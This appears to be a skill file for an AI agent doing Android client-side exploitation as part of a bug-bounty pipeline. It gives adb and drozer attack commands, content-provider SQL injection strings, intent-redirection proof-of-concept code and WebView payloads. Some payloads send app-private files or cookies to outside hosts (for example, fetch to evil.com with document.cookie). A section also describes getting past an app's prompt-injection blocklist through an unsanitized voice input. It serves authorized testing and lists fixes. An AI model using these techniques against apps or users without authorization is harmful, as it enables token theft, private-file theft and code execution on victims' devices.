---
name: hunt-android-client
description: >
  Android client-side exploitation — phase 8B of the mobile pipeline. Covers AND-CL-01..43:
  IPC component abuse (intent redirection, providers, PendingIntent), deep-link → WebView token theft,
  file theft via path traversal / Dirty Stream, WebView JS bridge abuse (incl. DSBridge, RN bridges),
  URL parser differentials (Uri.parse vs Chromium), scheme injection (javascript://), AI/LLM input
  channel bypass, multi-APK cross-app chains, data-at-rest, biometric bypass, tapjacking. Includes
  triage priority tiers (Tier 1 catches ~70% of vulns) and structured sink-to-source tracing.
  Grounded in 76 disclosed HackerOne reports + 25 MobileHackingLab lab benchmarks (100% detection).
  Replaces hunt-android-deep. Use after mobile-recon static pass when an emulator or rooted device is
  available. Pairs with mobile-dynamic-rig (rig setup), hunt-mobile-backend (API bugs), and
  mobile-baseline (VAPT hygiene). Output: findings JSON with threat_model field + AND-CL checklist.
sources: hackerone, oversecured (19 blog posts), microsoft-dirty-stream, google-mobile-vrp, mobilehackinglab (25 labs)
report_count: 76
oversecured_patterns: 16 (OS-01..OS-16)
benchmark: 64/65 (98.5%) across OVAA + InsecureBankv2 + 25 MHL labs
---

# hunt-android-client — phase 8B Android exploitation

Run AFTER mobile-recon (static) and mobile-dynamic-rig (device + proxy). Input is the exported-component
inventory, deep-link list, WebView config table and data-storage map from the static pass.

## Crown jewels (what actually gets paid)

| Pattern | Top payout | Report example |
|---|---|---|
| Deep link → WebView loads attacker URL → bearer token exfil | $6,337 | Basecamp 3 `proceed_to` bypass |
| Exported share/upload activity → path traversal → arbitrary file read | $3,500 | Mattermost `ShareActivity` lib injection |
| Deep link CSRF (follow, pay, link-account) | $2,940 | Periscope follow via deeplink |
| Intent redirection → FileProvider file theft (Oversecured pattern) | $1,000+ | `Access of Android protected components via embedded intent` |
| Exported WebView activity → UXSS / cookie theft | $1,000 | Lark Android exported WebView |
| PendingIntent hijack → contact theft | $250 | Nextcloud implicit PendingIntent |
| Content Provider SQLi | $150 | NextCloud Android provider injection |

## Pre-flight

```bash
# $P = target package, $A = component class
# Git Bash: prefix adb path args with MSYS_NO_PATHCONV=1
# Frida 17: Module.findGlobalExportByName('x'), not Module.findExportByName(null,'x')
# drozer 3.x: pipx install drozer (NOT the old py2 drozer-2.4.4)
```

## Triage priority (run highest-hit patterns first)

Benchmarked against 45 vulnerable apps (OVAA + InsecureBankv2 + 25 MobileHackingLab labs).
Run Tier 1 first — it catches ~70% of all findings in real apps.

### Tier 1 — WebView + deep links + exported components (~70% of vulns)
```bash
# WebView (hit 48% of MHL labs — single most productive pattern set)
rg -n "setJavaScriptEnabled|addJavascriptInterface|loadUrl\(|loadDataWithBaseURL|evaluateJavascript" $SRC
# Deep links (hit 44% of MHL labs)
grep -E 'scheme=|host=|pathPattern=|pathPrefix=' $M
rg -n "getIntent\(\)\.getData\|getStringExtra\|getParcelableExtra" $SRC
# Exported components (hit 24% of MHL labs)
grep -E 'exported="true"' $M
```

### Tier 2 — crypto + command injection + path traversal (~20% more)
```bash
rg -n "SecretKeySpec|\.secret|api[_-]?key|SIGNING_KEY|HMAC" $SRC
rg -n "Runtime\.exec|ProcessBuilder|\"sh\"|\"bash\"|system\(" $SRC
rg -n "getLastPathSegment|openFile|new File\(.*getString\|new File\(.*getParameter" $SRC
```

### Tier 3 — run on suspicion (native, deserialization, NoSQL, AI)
```bash
rg -n "System\.loadLibrary|System\.load\b|dlopen" $SRC
rg -n "ObjectInputStream|SnakeYAML|Yaml\.load|fromJson.*class" $SRC
rg -n "N1qlQuery|createQuery.*where\|rawQuery.*\+" $SRC
rg -n "PromptGuard|sanitize\(|SpeechRecognizer|onResults" $SRC
```

## Sink-to-source tracing (for every grep hit)

For each sink hit from the tiers above, trace back to confirm exploitability:

1. **Identify the method** — note the class and method name containing the sink
2. **Find callers** — `rg -n "methodName\(" $SRC` to find who calls it
3. **Check the data source** — does the caller receive data from:
   - Intent extras (`getStringExtra`, `getParcelableExtra`, `getData()`)
   - Deep link parameters (`getQueryParameter`, `getLastPathSegment`)
   - ContentProvider query results
   - Broadcast extras
   - Network response (attacker-controlled server)
   - User input (EditText, voice, file picker)
4. **Verdict** — if attacker-controlled data reaches the sink with no validation → exploitable
5. **If blocked** — note what validation exists (`contains()`, `startsWith()`, allowlist) and check for bypasses

This replaces ad-hoc manual tracing. Every Tier 1/2 grep hit gets this 5-step treatment.

## Gap 1 — IPC / exported components (AND-CL-01..10)

### Enumerate

```bash
aapt dump xmltree app.apk AndroidManifest.xml | less
adb shell dumpsys package $P | sed -n '/Activity Resolver Table/,/Permissions/p'
```
Use the MERGED manifest (SDK-added components). Before targetSdk 31, any component with an
`<intent-filter>` is exported by default. A `permission=` with `protectionLevel` normal/dangerous is
obtainable by any app — only `signature` is real protection.

`adb shell am/content` runs as the **shell UID** which holds many permissions. **Re-prove findings from
an unprivileged app context** (drozer agent or a PoC APK) before reporting.

### AND-CL-01 Exported component abuse
```bash
adb shell am start -n $P/$A                              # auth-gated screen reachable?
adb shell am start -W -n $P/$A --es url https://x.tld --ez admin true
adb shell am startservice -n $P/$SVC --es cmd x          # or am start-foreground-service on 8+
adb shell am broadcast -n $P/$RCV -a com.x.ACTION --es phone 123
```
Confirm: a post-login screen opens with data or actions, without a session. Report only if it exposes
data or actions — an empty landing page is not a finding.

### AND-CL-02 Intent redirection (CWE-926) — HIGH VALUE
Smell: exported component forwards an attacker-supplied Intent.
```bash
rg -n "getParcelableExtra\(|getParcelable\(|Intent.parseUri\(|startActivity\(.*getIntent\(\)|setResult\(.*getIntent|URI_ALLOW_UNSAFE|FLAG_GRANT_" out
```
The victim app launches the inner Intent, so **non-exported** components and its own FileProvider grants
become reachable.
```bash
# string-parsed form (parseUri):
adb shell am start -n $P/.ProxyActivity --es next 'intent:#Intent;component='$P'/.PrivateActivity;S.token=x;end'
# provider grant pivot (0x43 = GRANT_READ|GRANT_WRITE|GRANT_PERSISTABLE):
adb shell am start -n $P/.ProxyActivity --es next "intent:#Intent;action=android.intent.action.VIEW;data=content://$P.fileprovider/root/data/data/$P/shared_prefs/auth.xml;launchFlags=0x43;end"
```
Parcelable Intent extras need a PoC app:
```java
Intent inner = new Intent();
inner.setClassName(P, P + ".PrivateActivity");
inner.setData(Uri.parse("content://" + P + ".fileprovider/..."));
inner.addFlags(1 | 2); // FLAG_GRANT_READ|WRITE_URI_PERMISSION
startActivity(new Intent().setClassName(P, P + ".ProxyActivity").putExtra("extra_intent", inner));
```
SDK proxy activities: check the **merged** manifest for push/analytics trampolines that `parseUri` a
JSON field (`n_intent_uri`).

### AND-CL-03..04 Intent interception / spoofing
Grep `new Intent("custom.ACTION")` + `sendBroadcast(` without `setPackage`. Confirm resolver choice:
`adb shell am start -a <ACTION> -f 0x8` + `adb logcat | grep -i resolv`.

### AND-CL-05..07 Content providers — query, SQLi, file theft
```bash
adb shell content query  --uri content://AUTH/path
adb shell "content query --uri content://AUTH/x --projection \"* FROM sqlite_master--\""
adb shell "content query --uri content://AUTH/x --where \"1=1) UNION SELECT name,sql,1,1 FROM sqlite_master--\""
adb shell content read   --uri content://AUTH/files/../../shared_prefs/x.xml > out
```
Path-permission typo: protecting `/Keys` leaves `/Keys/` open — always try a trailing slash.
`writePermission` omitted while `readPermission` is set → any app can insert/update/delete.

**Oversecured provider checks (from content providers + file theft articles):**
- `openFile()` implementations that ignore the `mode` argument — caller requests "w" but code
  opens read-only or read-write regardless. Resolver checks mode, but provider code may not.
- Provider with `normal`-level custom permission forwards to `dangerous`-level system provider
  (e.g. contacts) → any app with normal permission reads contacts through the proxy.
- Two providers sharing the same `SQLiteOpenHelper` database — SQLi through the less-protected
  one reads the protected table's data.
- `call()` method: accepts either read or write permission. Check for sensitive actions in `call()`
  that aren't gated on the correct permission.
- Debug/utility actions inside providers (copy DB to SD card, dump data) reachable if ANY
  component passes attacker-supplied URIs to `ContentResolver.query()`.

**Dirty Stream** (AND-CL-07 variant): a share target (`ACTION_SEND`/`EXTRA_STREAM`) copies an
attacker-provider stream to `cacheDir/<DISPLAY_NAME>`. Return
`DISPLAY_NAME=../../shared_prefs/x.xml` or `../lib-main/libx.so` for arbitrary write → RCE if loaded.
Grep `OpenableColumns.DISPLAY_NAME|getLastPathSegment` + `FileOutputStream`.

### AND-CL-08 Exported services / AIDL
```bash
adb shell am startservice -n $P/$SVC --es cmd x
```
Decompile `Stub.onTransact` for AIDL services. Check for missing `checkCallingPermission`/`getCallingUid`.

### AND-CL-09 PendingIntent hijacking
```bash
rg -n "PendingIntent\.(getActivity|getBroadcast|getService)\(" out
```
Vulnerable shape: `FLAG_MUTABLE` (or no flag on targetSdk < 31) wrapping an implicit or empty Intent,
handed to notification/widget/setResult. Attacker calls `pi.send(ctx, 0, fillIntent)` to act as the
victim app. Missing `FLAG_ONE_SHOT` on one-time approvals allows replay.

### drozer 3.x quick reference
```bash
pipx install drozer
adb install drozer-agent.apk   # WithSecureLabs releases; toggle Embedded Server ON
adb forward tcp:31415 tcp:31415 && drozer console connect --server 127.0.0.1
```
```
run app.package.attacksurface $P
run app.activity.info -a $P
run scanner.provider.finduris -a $P
run scanner.provider.injection -a $P
run scanner.provider.traversal -a $P
run app.provider.read content://AUTH/../../../../data/data/$P/shared_prefs/x.xml
run app.broadcast.sniff --action A
```

## Gap 2 — Deep links (AND-CL-11..13)

```bash
adb shell dumpsys package $P | grep -A20 "Schemes:\|Authorities:"
adb shell am start -W -a android.intent.action.VIEW -d "scheme://host/path?p=v"
adb shell pm get-app-links $P                    # verification state (12+)
curl -s https://DOMAIN/.well-known/assetlinks.json
```

### AND-CL-11 Deep link misconfiguration
App Links without `autoVerify` or broken `assetlinks.json` → attacker app claims link → OAuth code /
magic-link theft. Check fingerprint matches: `apksigner verify --print-certs app.apk`.

### AND-CL-12 Insufficient URL validation via deep link — HIGH VALUE
```bash
adb shell am start -a android.intent.action.VIEW -d "app://open?url=https://attacker"
```
Bypass allowlists: `endsWith("trusted.com")` falls to `eviltrusted.com`. Also try
`https://trusted.com@evil.tld`, `%2f`, `%00`, mixed case, redirects from allowed domains.

### AND-CL-13 Deep link triggers sensitive action without confirmation
One-click link changes state (follow, pay, link-account, change email, logout). CSRF-like.

**Remote trigger page:**
```html
<a href="intent://host/path#Intent;scheme=myapp;package=PKG;S.url=https://attacker;end">tap</a>
```
Chrome adds `BROWSABLE` and strips component/selector. String (`S.`), int (`i.`), boolean (`B.`) extras
can be set from the web.

## Gap 3 — WebView exploitation (AND-CL-14..16)

### Static smells (expanded from Oversecured WebView checklist)
```bash
rg -n "addJavascriptInterface|setAllowFileAccess\(|setAllowUniversalAccessFromFileURLs|loadUrl\(|evaluateJavascript|shouldOverrideUrlLoading|Intent.parseUri|setWebContentsDebuggingEnabled" out
# Oversecured additions:
rg -n "loadDataWithBaseURL|shouldInterceptRequest|WebResourceResponse|CookieManager.*setCookie|onShowFileChooser|setAllowContentAccess|setGeolocationEnabled" out
```
**Oversecured WebView severity ranking** (from most to least dangerous):
1. `loadDataWithBaseURL` with attacker-controlled baseUrl or data → UXSS in any origin
2. `addJavascriptInterface` + attacker-controlled page load → token/data theft
3. `shouldInterceptRequest` + `getLastPathSegment()` → local file read (WebResourceResponse)
4. `evaluateJavascript`/`loadUrl("javascript:")` with string concatenation → JS injection
5. `shouldOverrideUrlLoading` + `Intent.parseUri` → non-exported component access
6. `onShowFileChooser` + implicit intent → private file theft via malicious file picker
7. `CookieManager.setCookie` with external URL → auth token leak to attacker domain
8. `setAllowContentAccess(true)` (default!) → WebView reads content:// providers

### AND-CL-14 WebView JS bridge abuse — HIGH VALUE
If `addJavascriptInterface(obj,"name")` is present AND the WebView loads attacker-influenced content:
```js
// from attacker page loaded in the WebView
window.Android.getToken();
window.Android.readFile('/data/data/PKG/...');
```
Dispatcher bridges (`invokeMethod(json)` with `handlerName`): call every registered handler. File-read
handlers bypass `setAllowFileAccess(false)`.

**Third-party JS bridge libraries** (grep catches `addJavascriptInterface` but miss these):
```bash
# DSBridge (DWebView auto-registers bridges — used in TokenBleed MHL lab)
rg -n "DWebView|DSBridge|dwebview|callHandler\|addHandlerForJava\|completionHandler" $SRC
# JsBridge (popular Chinese-origin bridge)
rg -n "WebViewJavascriptBridge|BridgeWebView|registerHandler\|callHandler" $SRC
# React Native WebView bridge
rg -n "ReactNativeWebView\.postMessage|onMessage.*nativeEvent" $SRC
# Cordova/Capacitor plugin bridge
rg -n "CordovaPlugin|@PluginMethod|MessageHandler" $SRC
```
DSBridge exposes methods annotated with `@JavascriptInterface` via a `DWebView` that auto-injects the
`_dsbridge` JS object. Look for the bridge name in `callHandler("methodName", ...)` calls in
attacker-reachable JS.

### AND-CL-15 WebView file access
`setAllowUniversalAccessFromFileURLs(true)` + attacker `file://` page → XHR reads any app-private file:
```js
x=new XMLHttpRequest();x.open('GET','file:///data/data/PKG/shared_prefs/auth.xml',false);x.send();
new Image().src='//a.tld/?'+btoa(x.responseText)
```

### AND-CL-16 intent:// handling in WebView
`shouldOverrideUrlLoading` launches `Intent.parseUri(url, URI_INTENT_SCHEME)` + `startActivity` without
`addCategory(BROWSABLE)`, `setComponent(null)`, `setSelector(null)` → any page in the WebView launches
**non-exported** components:
```html
<a href="intent:#Intent;component=PKG/.InternalActivity;S.url=https://attacker;end">x</a>
```
**Oversecured notes:** clearing component alone is NOT enough — the Intent can carry a `selector`
(`SEL`) that names a different component. Also: Parcelable/Serializable extras are stripped when
serialized to URI, but `URI_ALLOW_UNSAFE` re-enables grant flags. An implicit Intent can still
match a non-exported activity's intent-filter. **Fix chain:**
1. `intent.setComponent(null)` 2. `intent.setSelector(null)` 3. `intent.addCategory(BROWSABLE)`
4. Verify target is exported AND has no dangerous permissions.

## Gap 4 — Data at rest (AND-CL-20..31)

```bash
adb root
adb shell "find /data/data/$P /sdcard/Android/data/$P -type f 2>/dev/null"
adb shell "cd /data/data/$P && tar cf - ." > app_data.tar
rg -a -i "token|jwt|bearer|password|session|api[_-]?key|eyJ" app_data/
```

| ID | Check | Where | Confirm |
|---|---|---|---|
| AND-CL-20 | Backup theft | `adb backup -f b.ab $P` (pre-API 31 target) | Tokens/PII in unpacked tar |
| AND-CL-21 | Debuggable exploit | `adb shell run-as $P ls shared_prefs/` | Private data accessible |
| AND-CL-22 | Plaintext SharedPrefs | `shared_prefs/*.xml` | Tokens/PII in cleartext |
| AND-CL-23 | Unencrypted databases | `databases/*.db` via `sqlite3` | Tokens/PII in tables |
| AND-CL-24 | Unencrypted files | `files/`, `no_backup/`, Realm, MMKV, DataStore | Tokens/PII present |
| AND-CL-25 | HTTP cache | `cache/http-cache/`, `app_webview/` | Auth headers cached |
| AND-CL-26 | SD card storage | `/sdcard/Android/data/$P/` | Sensitive data readable |
| AND-CL-27 | Logcat | `adb logcat --pid=$(adb shell pidof -s $P)` | Tokens/PII in logs |
| AND-CL-29 | Clipboard | Hook `ClipboardManager.setPrimaryClip` | Sensitive data copyable |
| AND-CL-31 | Memory retention | fridump after logout | Tokens still in memory |
| AND-CL-37 | Data after logout | Re-check all storage after logout | Tokens/DB rows reusable |

## Gap 5 — Biometric & PIN bypass (AND-CL-32..33)

```bash
rg -n "BiometricPrompt|onAuthenticationSucceeded|CryptoObject|setUserAuthenticationRequired" out
```
Vulnerable: `BiometricPrompt.authenticate(promptInfo)` without `CryptoObject`, or
`onAuthenticationSucceeded` that never uses `result.getCryptoObject()`.
```bash
frida -U -f $P -l fingerprint-bypass.js                       # WithSecureLabs android-keystore-audit
frida -U -f $P --codeshare krapgras/android-biometric-bypass-update-android-11
# emulator shortcut: adb -e emu finger touch 1
```

## Gap 6 — UI redress (AND-CL-17..18)

### AND-CL-17 Tapjacking
Missing `filterTouchesWhenObscured` on sensitive screens. Android 12+ drops high-opacity overlay
touches. PoC: `carlospolop/Tapjacking-ExportedActivity`.

### AND-CL-18 Task hijacking (StrandHogg)
No `android:taskAffinity=""` + `launchMode="singleTask"`. Largely mitigated on **Android 11+**.
Verify: `adb shell dumpsys activity activities | grep -E "TaskRecord|affinity"`.

## Gap 7 — URL parser differentials (AND-CL-38..39)

### AND-CL-38 Uri.parse() vs WebView parser confusion — HIGH VALUE
When the app uses `android.net.Uri.parse(url).getHost()` for a security decision (allowlist check)
and then passes the same URL string to `webView.loadUrl(url)`, the two parsers can disagree on
what the host is. This is an increasingly common real-world bug class (paid by Google, Meta).

**Detection grep:**
```bash
rg -n "Uri\.parse\(.*\.getHost\(\)" $SRC
# Then check: is the same URL string later passed to loadUrl/loadDataWithBaseURL/openConnection?
rg -n "loadUrl\(|openConnection\(|URL\(" $SRC
```

**Known parser differentials:**
| Input | `Uri.parse().getHost()` | Chromium WebView | Exploitable? |
|---|---|---|---|
| `https://evil.com\@trusted.com/x` | `trusted.com` | `evil.com` | YES — bypasses allowlist |
| `https://evil.com%5C@trusted.com/x` | `trusted.com` | `evil.com` | YES — URL-encoded backslash |
| `https://trusted.com#@evil.com` | `trusted.com` | navigates to `trusted.com` | NO (fragment) |
| `https://trusted.com\@evil.com` (API <25) | `evil.com` | `evil.com` | Both agree, but app may check wrong |

**Real example (SecureVault MHL lab):** `Uri.parse("https://attacker.com\\@vault.mhc-internal").getHost()`
returns `vault.mhc-internal`, passes the allowlist check. Chromium normalizes `\` to `/` per WHATWG spec
and navigates to `attacker.com`. Bearer token sent to attacker via HTTP header.

**Fix verification:** App must use `java.net.URI` (throws on backslashes) or reject URLs containing
`\`, `@`, `%5C`, `%00` before parsing. Or: validate the URL AFTER WebView resolves it, in
`shouldOverrideUrlLoading`.

### AND-CL-39 Scheme validation bypass (javascript:// / data:// / file://)
When the app validates the **host** of a URL but not the **scheme**, these bypass the host check:

```bash
# Find URL validation that checks host but not scheme
rg -n "getHost\(\)|\.contains\(|\.endsWith\(|\.startsWith\(" $SRC | grep -i "url\|uri\|host"
# Then check: does the same code reject non-https schemes?
```

**Bypass payloads:**
```
javascript://trusted.com/%0aalert(document.cookie)
  → Uri.parse().getHost() = "trusted.com" (passes allowlist)
  → loadUrl() executes JavaScript (// is a JS comment, %0a is newline)

data:text/html,<script>fetch('https://evil.com/?c='+document.cookie)</script>
  → Some parsers return null host (may pass a null check)

file:///sdcard/exploit.html
  → If file access is enabled, loads attacker-placed file
```

**Real example (SecureVault MHL lab):** `javascript://portal.mhccorp.com/%0afetch(...)` passed host
validation because `Uri.parse()` treats `portal.mhccorp.com` as the authority, while Chromium executes
the JS after the `%0a` newline.

**Detection step:** For EVERY `loadUrl()` that uses a validated URL, check:
1. Is the scheme restricted to `https://` only?
2. If not → javascript://, data://, file:// bypasses are likely possible
3. Add to the PoC: `adb shell am start -d "deeplink://path?url=javascript://trusted.com/%250aalert(1)"`

## Gap 8 — AI/LLM input handling (AND-CL-40)

### AND-CL-40 AI input channel differential — EMERGING
Apps with AI/LLM features often have multiple input channels (text, voice, image, camera) that feed
the same backend. If input sanitization is applied inconsistently across channels, prompt injection
bypasses the guard on the unsanitized channel.

**Detection grep:**
```bash
# Find prompt guards / input sanitizers
rg -n "sanitize\(|PromptGuard|blocklist\|BLOCKED_PHRASES\|filterInput\|cleanPrompt" $SRC
# Find all input channels that call the API
rg -n "sendToApi\|sendPrompt\|sendMessage\|submitQuery\|chatRequest" $SRC
# Find voice/speech input (often bypasses text sanitizers)
rg -n "SpeechRecognizer|onResults\|RecognitionListener|voiceInput\|transcript" $SRC
# Find image/camera input (OCR text may bypass text sanitizers)
rg -n "onActivityResult.*IMAGE_CAPTURE\|CameraX\|ImageAnalysis\|TesseractOCR" $SRC
```

**Checklist:**
1. Identify ALL input paths that reach the AI backend (text, voice, image, file upload)
2. For each path, check: does it pass through the SAME sanitizer?
3. If ANY path skips the sanitizer → prompt injection via that channel
4. Check for hardcoded API signing keys (`SecretKeySpec`, `SIGNING_KEY`, `HMAC`) — covered by AND-CL-27
   but extra-impactful here: extracted key + unsanitized channel = fully forged API requests

**Real example (DreamForge MHL lab):** `PromptGuard.sanitize()` applied to text input at
`StudioActivity:442` but voice input at line 414 called `sendToApi(transcript, "voice")` directly,
bypassing the 15-phrase blocklist. Combined with hardcoded HMAC signing key in `DreamForgeApi:30`,
attacker could forge requests with arbitrary prompts.

## Gap 9 — Multi-APK / cross-app chains (AND-CL-41..42)

### AND-CL-41 Cross-app IPC chain analysis
Some apps ship as multiple APKs (main app + companion/dialer/anticheat). Vulnerabilities may span
APK boundaries — individually each app looks safe, but the chain across them is exploitable.

**Detection:**
```bash
# Check for companion apps (shared signing key)
apksigner verify --print-certs app1.apk | grep "SHA-256"
apksigner verify --print-certs app2.apk | grep "SHA-256"
# Same SHA-256 = same developer key = signature-level permissions are shared

# Check for sharedUserId (same sandbox)
grep "sharedUserId" decoded1/AndroidManifest.xml decoded2/AndroidManifest.xml

# Check for cross-app FileProvider grants
rg -n "FLAG_GRANT_READ_URI_PERMISSION\|FLAG_GRANT_WRITE_URI_PERMISSION" $SRC
rg -n "content://.*fileprovider\|FileProvider\.getUriForFile" $SRC
grep "provider.*fileprovider" $M
cat decoded/res/xml/*path*.xml 2>/dev/null

# Check for cross-app component launches
rg -n "setComponent\(.*ComponentName\|setClassName\(" $SRC | grep -v "this\.\|getPackageName"
```

**Attack patterns:**
1. **App A downloads file → shares to App B via FileProvider → App B loads it** (OffHook MHL lab:
   Members WebView downloads .so → FileProvider shares with Dialer's `ImportPluginActivity` →
   `System.load()` → RCE)
2. **App A has exported receiver → hijacks App B's API URL → steals JWT** (ArenaCompanion MHL lab:
   `ConfigReceiver` BroadcastReceiver overrides API base URL → JWT theft)
3. **Shared signing key makes signature-level permissions ineffective** — if both apps are from the
   same developer, `permission="com.app.MANAGE_PLUGINS"` with `protectionLevel="signature"` grants
   automatically

### AND-CL-42 FileProvider cross-grant escalation
When one app grants `FLAG_GRANT_READ_URI_PERMISSION` on its FileProvider to another app, and the
FileProvider's `file_paths.xml` is overly broad, the receiving app can read more than intended.

**Check:** After finding a cross-app IPC chain, examine BOTH apps' `file_paths.xml`:
```bash
cat decoded_app1/res/xml/*path*.xml
cat decoded_app2/res/xml/*path*.xml
```
If either has `<root-path path=""/>` or `<files-path path="."/>`, the grant exposes the entire
app-private directory to the other app.

## Gap 10 — Scheme injection in intent:// URIs (AND-CL-43)

### AND-CL-43 intent:// URI scheme injection
When a WebView's `shouldOverrideUrlLoading` handles `intent://` URIs via `Intent.parseUri()`,
check if the resulting intent's scheme, component, or selector is validated.

**Detection:**
```bash
rg -n "Intent\.parseUri\|URI_INTENT_SCHEME\|URI_ALLOW_UNSAFE" $SRC
```

**Exploitation:** Even if the app clears `setComponent(null)`, the intent can carry a `selector`
that targets non-exported components. Chrome strips selectors but most in-app WebViews do NOT.
```html
<a href="intent:#Intent;scheme=myapp;SEL;component=pkg/.InternalActivity;S.url=https://evil;end">x</a>
```

**Required fix chain** (all four steps, in order):
1. `intent.setComponent(null)`
2. `intent.setSelector(null)`
3. `intent.addCategory(Intent.CATEGORY_BROWSABLE)`
4. Verify target activity is exported and has no dangerous permissions

## Framework-specific notes

| Framework | Detect | IPC/WebView notes |
|---|---|---|
| Flutter | `libflutter.so`, `libapp.so` | Java hooks do nothing — pinning is in BoringSSL. Use reFlutter or pattern-scan `ssl_verify_peer_cert`. Bridge: hook `MethodChannel.$init` for channel names. |
| React Native | `index.android.bundle` (Hermes or plain JS) | **Critical logic is in the JS bundle, not Java.** Decompile Hermes with `hermes-dec`. Check: `ReactNativeWebView.postMessage` bridges (AND-CL-14), RNFS `downloadFile` path traversal (OS-08), OTA update hijack (CodePush/custom `ota_config.json` without signature = MITM code exec). `react-native-mmkv` < 2.11.0 logs encryption key to logcat. See mobile-recon React Native section for full methodology. |
| Xamarin/MAUI | `.dll` assemblies | `frida-xamarin-unpin` — **attach after launch** (Mono not initialized at spawn). Decompile with ILSpy/dnSpyEx. |
| Cordova/Capacitor | `assets/www/` | XSS in the WebView can call every exposed plugin. Bridge tamper: hook `CordovaPlugin.execute`. |
| Unity | `libil2cpp.so` + `global-metadata.dat` | **jadx shows only engine boilerplate — skip Java source.** Use Il2CppDumper for C# stubs, or `strings global-metadata.dat` for URL/key/method extraction. Manifest analysis still works for deep links + exported components. CVE-2025-59489: exported `UnityPlayerActivity` reads `-xrsdk-pre-init-library` from extras → dlopen. See mobile-recon Unity section for full methodology. |

## Output contract

### Findings JSON
```json
{
  "id": "AND-CL-02",
  "title": "Intent redirection in ExportedActivity allows FileProvider file theft",
  "severity": "High",
  "threat_model": "co-installed-app",
  "attacker": "Any installed app, no permissions needed",
  "evidence": "PoC APK reads /data/data/PKG/shared_prefs/auth.xml via content:// grant",
  "poc": "attacker-apk.zip",
  "checklist": "[x] AND-CL-02 Intent redirection — intent extra forwarded to startActivity without validation"
}
```

### Threat model tags
| Tag | Meaning | Typical severity |
|---|---|---|
| `remote` | No device access (backend, 0-click) | Full |
| `one-click` | Victim taps a link (BROWSABLE deep link, intent://) | High |
| `co-installed-app` | Malicious app, no special permissions | Med–High |
| `mitm` | Network position | Med |
| `physical` | Physical access / root / ADB | Low–Info |

### Checklist lines
Write `[x]` tested with evidence, `[~]` blocked with reason, `[ ]` open:
```
- [x] AND-CL-02 Intent redirection — ExportedActivity forwards Parcelable Intent to startActivity; PoC reads auth.xml via FileProvider grant
- [~] AND-CL-20 Backup theft — targetSdk 33, adb backup returns empty (blocked: API 31+ excludes app data)
- [ ] AND-CL-14 WebView JS bridge — pending: addJavascriptInterface found in ChatWebView, need attacker content path
```

## Patterns from disclosed reports (76 Android + cross-platform)

### Pattern 1: `proceed_to` / redirect param → bearer theft ($6,337)
Basecamp 3: deep link handler validated `url.startsWith("https://basecamp.com")` but the page had a
`proceed_to` param. WebView followed the redirect, bearer token leaked in the Referer to attacker's
domain. **Hunt for:** `proceed_to`, `redirect`, `next`, `return_url`, `callback`, `continue`,
`goto` query params in ANY deep link or WebView-loading flow. Bypass allowlists:
- `endsWith("target.com")` → `eviltarget.com`
- `startsWith("https://target.com")` → `https://target.com.evil.tld`
- `contains("target.com")` → `https://evil.tld/target.com/`
- `URL.getHost()` → `https://target.com@evil.tld` (authority confusion)
- `Uri.getLastPathSegment()` → decodes `%2F` before splitting, so `..%2f..%2ftoken` traverses

### Pattern 2: ShareActivity → lib injection → RCE (Mattermost, Critical)
`RealPathUtil.java` didn't sanitize `../`. Attacker shares a file with
`DISPLAY_NAME=../../lib-main/libnative.so` via `ACTION_SEND`. The share target copies it into the
app's lib directory. On next launch, `System.loadLibrary` loads the attacker's native code.
**Detection grep:** `OpenableColumns.DISPLAY_NAME`, `getColumnIndex.*_display_name`,
`FileOutputStream` near `getLastPathSegment()` or `DISPLAY_NAME`.

### Pattern 3: Exported activity → upload private files → exfil (OwnCloud $750)
`ReceiveExternalFilesActivity` accepted `file://` URIs pointing to the app's own internal storage.
A malicious app provides `file:///data/data/com.owncloud.android/databases/filelist.db` — the
target app reads it with its own permissions and uploads it to the attacker's OwnCloud server.
**Hunt for:** any exported activity that does file I/O on a caller-supplied URI.

### Pattern 4: Symlink file exfil (Slack $500)
Attacker app creates a symlink: `ln -s /data/data/com.Slack/databases/tokens.db ./innocent.jpg`.
Then shares the symlink via `ACTION_SEND`. Target app follows the symlink with its own UID,
reading the private file. **Works because:** file:// URI resolution follows symlinks, and the
target app's read happens under its own identity, not the caller's.
**Detection grep:** `ContentResolver.openInputStream`, `new FileInputStream` near intent-received
file paths.

### Pattern 5: InAppBrowser token theft (Reddit, Medium)
In-app browser opens links without scheme/host validation. Load `https://evil.tld` → JS reads
the WebView's cookies (auth token), or the WebView has a JS bridge that exposes tokens.
**Key difference from WebView XSS:** the attacker content loads in a FIRST-PARTY origin inside
the app's WebView, inheriting cookie access.

### Pattern 6: Push notification WebView session theft (PayPal, Medium)
`push_notification_webview` deep link loaded any URL in an authenticated WebView without endpoint
validation. Attacker sends a push notification (or triggers the deep link directly) with
`url=https://attacker`. The WebView sends auth cookies to the attacker's domain.

### Pattern 7: Debug deep link → forced logout DoS (Yelp, Basecamp, Medium)
Exported activity or debug deep link that triggers logout flow. Any installed app or webpage can
repeatedly invoke it, creating persistent DoS. `StartActivity` exported without permission guard →
kills session. Usually Low/Medium severity, but demonstrates exported-component risk.

### Pattern 8: ZIP extract path traversal (LINE Android $475)
ZIP file shared with the app containing entries like `../../../shared_prefs/malicious.xml`.
App extracts without sanitizing `ZipEntry.getName()`. **Detection grep:** `ZipEntry`,
`getName()`, `File(extractDir, entry.getName())` without `getCanonicalPath()` check.

### Pattern 9: Content provider path-permission bypass (Nextcloud, multiple)
Protecting `/Keys` in `path-permission` leaves `/Keys/` (trailing slash) open. Also:
`readPermission` set but `writePermission` omitted → any app can insert/update/delete.
**Always test:** trailing slash, double slash, URL encoding on provider paths.

### Pattern 10: Oversecured intent redirection → FileProvider chain
The canonical chain from Oversecured research:
1. Exported `ProxyActivity` has `getParcelableExtra("next_intent")` → `startActivity()`
2. Inner Intent targets the app's own FileProvider: `content://pkg.fileprovider/root/data/data/pkg/shared_prefs/auth.xml`
3. Inner Intent carries `FLAG_GRANT_READ_URI_PERMISSION` (flag 0x1)
4. The proxy launches with the VICTIM APP's identity → grants URI permission to attacker
5. Attacker's `ContentResolver.openInputStream()` reads the file

**FileProvider misconfiguration amplifier:** `<root-path path=""/>` in `file_paths.xml` exposes
the ENTIRE filesystem through the provider, not just app-private files.

### Pattern 11: Dirty Stream (Microsoft, 4B+ installs affected)
Specific implementation in the wild (Xiaomi File Manager, WPS Office):
1. Target app registers `ACTION_SEND` with `EXTRA_STREAM`
2. Target copies the file using the provider's `DISPLAY_NAME` column as the output filename
3. Attacker's provider returns `DISPLAY_NAME = "../../shared_prefs/evil.xml"` or `"../lib-main/libx.so"`
4. Write lands in the app's home directory → config overwrite or native code injection
5. If lib loaded on next launch → RCE

